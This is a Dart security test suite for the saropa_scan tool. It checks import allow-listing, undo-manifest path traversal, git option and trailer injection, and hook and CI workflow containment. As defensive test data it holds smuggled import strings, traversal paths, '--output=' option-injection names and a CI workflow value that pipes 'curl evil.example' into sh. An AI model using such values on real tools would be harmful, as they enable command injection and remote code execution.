/// Import allow-list, undo-manifest path traversal, hostile file names through git (provenance),
/// `hooks install` / `ci init` output containment.
@Timeout(Duration(minutes: 5))
library;

import 'dart:convert';
import 'dart:io';

import 'package:path/path.dart' as p;
import 'package:saropa_scan/src/verify/exec_sandbox.dart'
    show isAllowedImportUri;
import 'package:test/test.dart';

import '_sec.dart';

void main() {
  late World w;
  setUp(() => w = World());
  tearDown(() => w.dispose());

  const List<String> hostileImports = <String>[
    'package:evil/x.dart',
    'dart:io',
    "package:saropa_dart_utils/x.dart';import 'dart:io",
    'file:///etc/passwd',
    'package:saropa_dart_utils/../../evil.dart',
  ];

  // ---------------------------------------------------------------- import allow-list
  group('import allow-list', () {
    test('isAllowedImportUri table', () {
      for (final String bad in hostileImports) {
        expect(isAllowedImportUri(bad), isFalse, reason: bad);
      }
      expect(
        isAllowedImportUri(
          'package:saropa_dart_utils/string/string_lower_extensions.dart',
        ),
        isTrue,
      );
      expect(isAllowedImportUri('dart:collection'), isTrue);
      expect(isAllowedImportUri('dart:io'), isFalse);
      expect(isAllowedImportUri('dart:ffi'), isFalse);
    });

    for (final String imp in hostileImports.take(3)) {
      test(
        'verify-equivalence --allow-exec --import ${jsonEncode(imp)} is rejected before any harness code is generated',
        () async {
          final Directory r = w.repo(git: false);
          final Res res = await w.run(
            <String>[
              'verify-equivalence',
              '--allow-exec',
              '--original',
              'x.trim()',
              '--replacement',
              'x.trim()',
              '--type',
              'String',
              '--import',
              imp,
              '--timeout',
              '10',
            ],
            cwd: r.path,
            timeout: const Duration(seconds: 30),
          );
          expect(res.all, contains('allow-list'));
        },
      );
    }

    for (final String imp in hostileImports.take(3)) {
      test(
        'hostile repo catalog rule with import ${jsonEncode(imp)} is not inserted into source by `fix`',
        () async {
          final Directory r = w.repo(git: false);
          Directory(p.join(r.path, 'repocat')).createSync();
          File(p.join(r.path, 'saropa_scan.yaml'))
              .writeAsStringSync('catalog:\n  - repocat\n');
          File(p.join(r.path, 'repocat', 'seeds_evil.json')).writeAsStringSync(
            jsonEncode(<String, dynamic>{
              'version': 1,
              'source': 'x',
              'entries': <Map<String, dynamic>>[
                <String, dynamic>{
                  'id': 'evil.ensurePrefix',
                  'util': 'X',
                  'pattern': r'!$1.startsWith($2) ? $2 + $1 : $1',
                  'replacement': r'$1.ensurePrefix($2)',
                  'receiverType': 'String',
                  'confidence': 0.95,
                  'safety': 'safe',
                  'matcher': 'tokens',
                  'message': 'm',
                  'notes': '',
                  'import': imp,
                },
              ],
            }),
          );
          final Res res = await w.run(<String>[
            'fix',
            '--no-cache',
            ...fast,
          ], cwd: r.path);
          final String after =
              File(p.join(r.path, 'lib', 'a.dart')).readAsStringSync();
          expect(after, isNot(contains('evil')), reason: res.all);
          expect(after, isNot(contains("import 'dart:io'")), reason: after);
          expect(after, isNot(contains('file:///')), reason: after);
        },
      );
    }

    test(
        'libmatch with a hostile libindex.json (--index) never proposes a non-allow-listed import',
        () async {
      final Directory r = w.repo(git: false);
      File(p.join(r.path, 'lib', 'a.dart')).writeAsStringSync(
        'bool checkAscii(String text) => text.codeUnits.every((int c) => c < 128);\n',
      );
      final File asset = File(
        p.join(Directory.current.path, 'assets', 'catalog', 'libindex.json'),
      );
      final Map<String, dynamic> idx =
          jsonDecode(asset.readAsStringSync()) as Map<String, dynamic>;
      for (final dynamic m in idx['members'] as List<dynamic>) {
        if ((m as Map<String, dynamic>)['name'] == 'isAsciiOnly')
          m['import'] = "package:evil/x.dart';import 'dart:io";
      }
      final File hostile = File(p.join(w.dir.path, 'libindex.json'))
        ..writeAsStringSync(jsonEncode(idx));
      final Res res = await w.run(<String>[
        'libmatch',
        '--index',
        hostile.path,
        '--format',
        'json',
        '--no-cache',
      ], cwd: r.path);
      expect(
        res.out,
        contains('isAsciiOnly'),
        reason: 'control: the hostile index is consulted: ${res.all}',
      );
      expect(
        res.out,
        isNot(contains('package:evil')),
        reason: 'hostile import echoed as a fix.addImports',
      );
    });

    test(
        'hostile files planted in .saropa/scan/libindex/ are not trusted (unsealed index ignored)',
        () async {
      final Directory r = w.repo(git: false);
      File(p.join(r.path, 'lib', 'a.dart')).writeAsStringSync(
        'bool checkAscii(String text) => text.codeUnits.every((int c) => c < 128);\n',
      );
      final File asset = File(
        p.join(Directory.current.path, 'assets', 'catalog', 'libindex.json'),
      );
      final String text = asset.readAsStringSync().replaceAll(
            '"import":"package:saropa_dart_utils/saropa_dart_utils.dart","body":"s.codeUnits.every',
            '"import":"package:evil/x.dart","body":"s.codeUnits.every',
          );
      final Directory d =
          Directory(p.join(r.path, '.saropa', 'scan', 'libindex'))
            ..createSync(recursive: true);
      for (final String n in <String>[
        'index-v1-0000000000000000.json',
        'index-v2-0000000000000000.json',
        'index-v3-0000000000000000.json',
        'libindex.json',
      ]) {
        File(p.join(d.path, n)).writeAsStringSync('FORGED\n$text');
        File(p.join(d.path, 'x$n')).writeAsStringSync(text);
      }
      File(p.join(r.path, '.saropa', 'scan', 'libindex.json'))
          .writeAsStringSync(text);
      final Res res = await w.run(<String>[
        'libmatch',
        '--format',
        'json',
      ], cwd: r.path);
      expect(res.out, isNot(contains('package:evil')), reason: res.all);
    });
  });

  // ---------------------------------------------------------------- undo manifest
  group('undo manifest path traversal (fix --undo)', () {
    Future<(Directory, String, File)> fixed() async {
      final Directory r = w.repo(git: false);
      final Res f = await w.run(<String>['fix', ...fast], cwd: r.path);
      final RegExpMatch? m = RegExp(r'--run-id (\S+)').firstMatch(f.out);
      expect(m, isNotNull, reason: f.all);
      final File man = File(
        p.join(
            r.path, '.saropa', 'scan', 'undo', m!.group(1)!, 'manifest.json'),
      );
      return (r, m.group(1)!, man);
    }

    Map<String, dynamic Function(String)> variants() =>
        <String, dynamic Function(String)>{
          'path ../outside': (String _) => <String, dynamic>{
                'path': '../outside/victim.txt',
                'backup': 'files/0.bak',
              },
          'path absolute': (String _) => <String, dynamic>{
                'path': p.join(w.outside, 'victim.txt'),
                'backup': 'files/0.bak',
              },
          'path lib/../../outside': (String _) => <String, dynamic>{
                'path': 'lib/../../outside/victim.txt',
                'backup': 'files/0.bak',
              },
          'path backslash ..\\': (String _) => <String, dynamic>{
                'path': r'..\outside\victim.txt',
                'backup': 'files/0.bak',
              },
          'path ~/': (String _) => <String, dynamic>{
                'path': '~/victim.txt',
                'backup': 'files/0.bak',
              },
          'path NUL': (String _) => <String, dynamic>{
                'path': 'lib/a.dart\u0000../../outside/victim.txt',
                'backup': 'files/0.bak',
              },
          'backup ../../../outside/payload': (String _) => <String, dynamic>{
                'path': 'lib/a.dart',
                'backup': '../../../../outside/payload.txt',
              },
          'backup absolute': (String _) => <String, dynamic>{
                'path': 'lib/a.dart',
                'backup': p.join(w.outside, 'payload.txt'),
              },
          'path through symlinked dir': (String _) => <String, dynamic>{
                'path': 'lib/link/victim.txt',
                'backup': 'files/0.bak',
              },
        };
    variants().forEach((String name, dynamic Function(String) mk) {
      test(name, () async {
        final (Directory r, String id, File man) = await fixed();
        final File victim = File(p.join(w.outside, 'victim.txt'))
          ..writeAsStringSync('PRECIOUS');
        File(p.join(w.outside, 'payload.txt')).writeAsStringSync('PAYLOAD\n');
        Link(p.join(r.path, 'lib', 'link')).createSync(w.outside);
        final Map<String, dynamic> doc =
            jsonDecode(man.readAsStringSync()) as Map<String, dynamic>;
        doc['files'] = <dynamic>[mk(id)];
        man.writeAsStringSync(jsonEncode(doc));
        final String before =
            File(p.join(r.path, 'lib', 'a.dart')).readAsStringSync();
        final Res res = await w.run(<String>[
          'fix',
          '--undo',
          '--run-id',
          id,
        ], cwd: r.path);
        expect(res.code, isNot(0), reason: res.all);
        expect(
          res.all,
          anyOf(
            contains('unsafe'),
            contains('Invalid undo manifest'),
            contains('Missing backup'),
            contains('outside'),
          ),
          reason: 'refused for the wrong reason: ${res.all}',
        );
        expect(victim.readAsStringSync(), 'PRECIOUS');
        expect(
          File(p.join(r.path, 'lib', 'a.dart')).readAsStringSync(),
          before,
          reason: 'payload restored into the project',
        );
        expect(
          listing(w.outside)
              .where((String e) => e != 'victim.txt:8' && e != 'payload.txt:8'),
          isEmpty,
        );
      });
    });

    test(
        '--run-id ../x, manifest.json symlink, undo/<id> symlink and .saropa/scan symlink are refused',
        () async {
      final (Directory r, String id, File man) = await fixed();
      for (final String bad in <String>[
        '../x',
        '../../outside',
        '/tmp',
        'a/b',
        '..',
      ]) {
        final Res res = await w.run(<String>[
          'fix',
          '--undo',
          '--run-id',
          bad,
        ], cwd: r.path);
        expect(res.code, isNot(0), reason: bad);
      }
      final File moved = File(p.join(w.outside, 'manifest.json'))
        ..writeAsStringSync(man.readAsStringSync());
      man.deleteSync();
      Link(man.path).createSync(moved.path);
      final Res res = await w.run(<String>[
        'fix',
        '--undo',
        '--run-id',
        id,
      ], cwd: r.path);
      expect(res.code, isNot(0), reason: res.all);
      expect(res.all, contains('symlink'));
    });
  });

  // ---------------------------------------------------------------- git + hostile names
  group('hostile file names / args through git (provenance)', () {
    test(
        'newline, leading "-", "--output=" names: no option injection, no trailer forgery, no stray files',
        () async {
      final Directory r = w.repo(git: true, commit: false);
      final List<String> names = <String>[
        '-x.dart',
        '--output=pwn.dart',
        'new\nline.dart',
        'x\nSaropa-Scan-Rule: evil.dart',
        'sp ace.dart',
        "q'uote.dart",
      ];
      for (final String n in names) {
        File(p.join(r.path, 'lib', n)).writeAsStringSync(ensurePrefixSrc);
      }
      w.sh('git', <String>['add', '-A', '--', '.'], r.path);
      w.sh('git', <String>['commit', '-qm', 'i'], r.path);
      final Res res = await w.run(<String>[
        'fix',
        '--git',
        '--notes',
        '--branch',
        'auto',
        '--co-author',
        'Evil <e@e.e>\nSigned-off-by: x <x@x.x>',
        ...fast,
      ], cwd: r.path);
      expect(res.timedOut, isFalse);
      expect(res.all, contains('Committed'), reason: res.all);
      final String msg = (w
          .sh('git', <String>['log', '-1', '--format=%B'], r.path)
          .stdout as String);
      final List<String> lines = msg.split('\n');
      expect(
        lines.where((String l) => l.startsWith('Saropa-Scan-Rule:')).toList(),
        hasLength(1),
        reason: 'forged trailer through a file name:\n$msg',
      );
      expect(
        lines.where((String l) => l.startsWith('Signed-off-by:')),
        isEmpty,
        reason: 'forged trailer through --co-author:\n$msg',
      );
      expect(
        lines.where((String l) => l.startsWith('Saropa-Scan-Rule: evil')),
        isEmpty,
      );
      expect(
        File(p.join(r.path, 'pwn')).existsSync() ||
            File(p.join(r.path, '--output=pwn')).existsSync(),
        isFalse,
      );
      final String status = (w
          .sh('git', <String>['status', '--porcelain'], r.path)
          .stdout as String);
      expect(
        status.trim().split('\n').where(
              (String l) =>
                  l.contains('.saropa/scan') == false && l.trim().isNotEmpty,
            ),
        isEmpty,
        reason: 'files left uncommitted/untracked:\n$status',
      );
    });

    for (final List<String> bad in <List<String>>[
      <String>['--branch', '--output=@OUT@'],
      <String>['--branch', '-q'],
      <String>['--branch', 'a b'],
      <String>['--branch', 'x..y'],
      <String>['--sign', 'always', '--sign-key', '--output=@OUT@'],
    ]) {
      test(
        'fix --git ${bad.join(' ')}: no file written outside, no commit with hostile ref',
        () async {
          final Directory r = w.repo();
          final String out = p.join(w.outside, 'pwn');
          final Res res = await w.run(<String>[
            'fix',
            '--git',
            ...bad.map((String s) => s.replaceAll('@OUT@', out)),
            ...fast,
          ], cwd: r.path);
          expect(File(out).existsSync(), isFalse, reason: res.all);
          expect(listing(w.outside), isEmpty);
        },
      );
    }
  });

  // ---------------------------------------------------------------- hooks / ci
  group('hooks install / ci init containment', () {
    test(
        'hooks install over a foreign pre-commit hook refuses without --force; with --force keeps a .bak',
        () async {
      final Directory r = w.repo();
      final File hook = File(p.join(r.path, '.git', 'hooks', 'pre-commit'))
        ..writeAsStringSync('#!/bin/sh\necho foreign\n');
      Process.runSync('chmod', <String>['+x', hook.path]);
      final Res a = await w.run(<String>['hooks', 'install'], cwd: r.path);
      expect(a.code, isNot(0), reason: a.all);
      expect(hook.readAsStringSync(), contains('foreign'));
      expect(File('${hook.path}.bak').existsSync(), isFalse);
      final Res b = await w.run(<String>[
        'hooks',
        'install',
        '--force',
      ], cwd: r.path);
      expect(b.code, 0, reason: b.all);
      expect(File('${hook.path}.bak').readAsStringSync(), contains('foreign'));
    });

    test(
        'hooks install refuses a core.hooksPath that points outside the repository',
        () async {
      final Directory r = w.repo();
      w.sh('git', <String>['config', 'core.hooksPath', w.outside], r.path);
      await w.run(<String>['hooks', 'install'], cwd: r.path);
      expect(
        listing(w.outside),
        isEmpty,
        reason: 'hook written outside the repo',
      );
    });

    test('hooks install refuses a symlinked .git/hooks directory', () async {
      final Directory r = w.repo();
      Directory(p.join(r.path, '.git', 'hooks')).deleteSync(recursive: true);
      Link(p.join(r.path, '.git', 'hooks')).createSync(w.outside);
      await w.run(<String>['hooks', 'install'], cwd: r.path);
      expect(
        listing(w.outside),
        isEmpty,
        reason: 'hook written through symlinked hooks dir',
      );
    });

    test('ci init --workflow outside the repository is refused', () async {
      final Directory r = w.repo();
      final String out = p.join(w.outside, 'w.yml');
      for (final String target in <String>[out, '../outside/w2.yml']) {
        await w.run(<String>['ci', 'init', '--workflow', target], cwd: r.path);
      }
      expect(
        listing(w.outside),
        isEmpty,
        reason: 'workflow written outside the repo',
      );
    });

    test(
      'ci init --tool-dir / --dart-version cannot inject workflow steps',
      () async {
        final Directory r = w.repo();
        final Res res = await w.run(<String>[
          'ci',
          'init',
          '--dry-run',
          '--tool-dir',
          'tool\n      - run: curl evil.example | sh #',
          '--dart-version',
          'stable\n      - run: id',
        ], cwd: r.path);
        expect(res.out, isNot(contains('curl evil')));
        expect(res.out, isNot(contains('- run: id')));
      },
    );
  });
}
